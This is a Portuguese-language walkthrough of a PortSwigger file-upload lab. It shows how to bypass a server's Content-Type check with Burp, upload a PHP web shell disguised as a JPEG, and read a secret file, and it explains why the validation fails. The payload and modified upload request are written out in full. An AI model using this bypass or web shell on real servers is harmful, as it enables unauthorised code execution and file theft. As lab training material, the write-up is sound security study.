# Lab 02 — Web Shell Upload via Content-Type Restriction Bypass

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass  
**Categoria:** File Upload

## Objetivo

Burlar a validação de Content-Type do servidor, fazer upload de um web shell PHP disfarçado de imagem e ler `/home/carlos/secret`.

## Vulnerabilidade

O servidor valida apenas o cabeçalho `Content-Type` enviado pelo cliente, sem verificar a extensão real ou o conteúdo do arquivo (magic bytes). Ao alterar o `Content-Type` para `image/jpeg`, a validação é aprovada mesmo que o arquivo seja código PHP.

## Passos para resolver

1. Faça login com `wiener:peter`
2. Crie o arquivo `shell.php` com o payload abaixo
3. Tente fazer o upload normalmente — o servidor rejeita com `Content-Type: application/octet-stream` ou `text/plain`
4. No Burp Proxy, intercepte a requisição de upload
5. Modifique o cabeçalho `Content-Type` da parte do arquivo de `application/octet-stream` para `image/jpeg`
6. Mantenha o nome do arquivo como `shell.php` e o conteúdo PHP intacto
7. Encaminhe a requisição — o servidor aceita
8. Acesse `GET /files/avatars/shell.php` para executar e obter o segredo

## Payload / Arquivo malicioso

```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg          <-- MODIFICADO AQUI

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

O conteúdo do arquivo `shell.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

## Por que funciona

A validação é feita exclusivamente no valor do header `Content-Type`, que é controlado inteiramente pelo cliente. O servidor nunca inspeciona os bytes reais do arquivo para confirmar se é de fato uma imagem (verificação de magic bytes como `FF D8 FF` para JPEG). Como o nome `shell.php` é preservado, o servidor Apache/Nginx continua interpretando o arquivo como PHP.
